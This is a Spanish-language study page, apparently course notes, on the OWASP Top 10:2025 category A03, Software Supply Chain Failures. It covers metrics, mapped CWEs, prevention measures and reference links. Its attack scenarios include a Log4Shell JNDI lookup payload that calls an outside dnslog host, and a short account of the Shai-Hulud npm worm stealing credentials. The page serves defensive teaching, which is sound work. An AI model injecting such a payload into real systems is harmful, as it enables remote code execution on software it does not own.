---
title: A03:2025 Software Supply Chain Failures
description: Fallos en la cadena de suministro de software.
sidebar:
  order: 3
---

Amplía la categoría "Componentes vulnerables y desactualizados" de 2021. Cubre librerías, herramientas de construcción, pipelines CI/CD, repositorios, CDN y mecanismos de actualización.

## Métricas 2025

| CWEs | Incidencia máx. / prom. | Cobertura máx. / prom. | Explotación / impacto | Ocurrencias | CVEs |
| ---: | ---: | ---: | ---: | ---: | ---: |
| 6 | 9.56 % / 5.72 % | 65.42 % / 27.47 % | 8.17 / 5.23 | 215,248 | 11 |

## CWEs incluidas

OWASP 2025 mapea 6 CWEs a esta categoría:

- `CWE-447`: uso de una función obsoleta.
- `CWE-1035`: uso de componentes con vulnerabilidades conocidas (heredada del Top 10:2017, A9).
- `CWE-1104`: uso de componentes de terceros no mantenidos.
- `CWE-1329`: dependencia de un componente que no se puede actualizar.
- `CWE-1357`: dependencia de un componente poco confiable.
- `CWE-1395`: dependencia de un componente de terceros vulnerable.

:::note
En los apuntes de clase también aparecen `CWE-829` (inclusión de funcionalidad no confiable) y `CWE-494` (descarga de código sin verificación de integridad) junto a esta categoría. Son temas de cadena de suministro, pero la ficha oficial de OWASP 2025 las asigna a [A08](../a08-software-data-integrity-failures/).
:::

## ¿Cómo prevenirlo?

- Eliminar dependencias, funciones y archivos innecesarios.
- Generar y mantener un **SBOM** (*Software Bill of Materials*) con las versiones de cada componente.
- Fijar versiones y revisar los archivos de bloqueo (*lockfiles*).
- Monitorear de forma continua CVE y NVD.
- Verificar la procedencia e integridad de paquetes, imágenes y herramientas de *build*.

## Escenarios de ataque

1. **CVE-2021-44228 (Apache Log4j2 ≤ 2.14.1):** ejecución remota mediante búsquedas JNDI/LDAP en los logs (`${jndi:ldap://<sub-dominio>.dnslog.cn/}`). *Solución:* actualizar a Log4j ≥ 2.16.0.
2. **Shai-Hulud (npm, 2025):** se comprometieron cuentas de mantenedores y se publicaron versiones maliciosas de paquetes legítimos. Los pipelines CI/CD las descargaron automáticamente sin verificar integridad, y se robaron tokens y credenciales para propagarse.

## Según la ficha oficial de OWASP

**Medidas adicionales de la ficha oficial:**

- Rastrear también las dependencias transitivas dentro del SBOM.
- Obtener los componentes de fuentes confiables y firmadas.
- Reforzar los sistemas de *build* con separación de funciones.
- Registrar los cambios en CI/CD, repositorios y artefactos.
- Usar despliegues escalonados (*staged rollouts*).

**Para profundizar:**

- Ficha oficial: <https://top10.owasp.org/2025/A03_2025-Software_Supply_Chain_Failures/>
- Capítulo ASVS: V15 Secure Coding and Architecture
- OWASP Cheat Sheets: [Dependency Graph SBOM](https://cheatsheetseries.owasp.org/cheatsheets/Dependency_Graph_SBOM_Cheat_Sheet.html), [Vulnerable Dependency Management](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html), [Software Supply Chain Security](https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html)

<details>
<summary>Lista completa de las 6 CWE mapeadas</summary>

- [CWE-447](https://cwe.mitre.org/data/definitions/447.html): Use of Obsolete Function
- [CWE-1035](https://cwe.mitre.org/data/definitions/1035.html): 2017 Top Ten A9: Using Components with Known Vulnerabilities
- [CWE-1104](https://cwe.mitre.org/data/definitions/1104.html): Use of Unmaintained Third Party Components
- [CWE-1329](https://cwe.mitre.org/data/definitions/1329.html): Reliance on Component That is Not Updateable
- [CWE-1357](https://cwe.mitre.org/data/definitions/1357.html): Reliance on Insufficiently Trustworthy Component
- [CWE-1395](https://cwe.mitre.org/data/definitions/1395.html): Dependency on Vulnerable Third-Party Component

Fuente: [OWASP Top 10:2025](https://top10.owasp.org/2025/A03_2025-Software_Supply_Chain_Failures/).

</details>
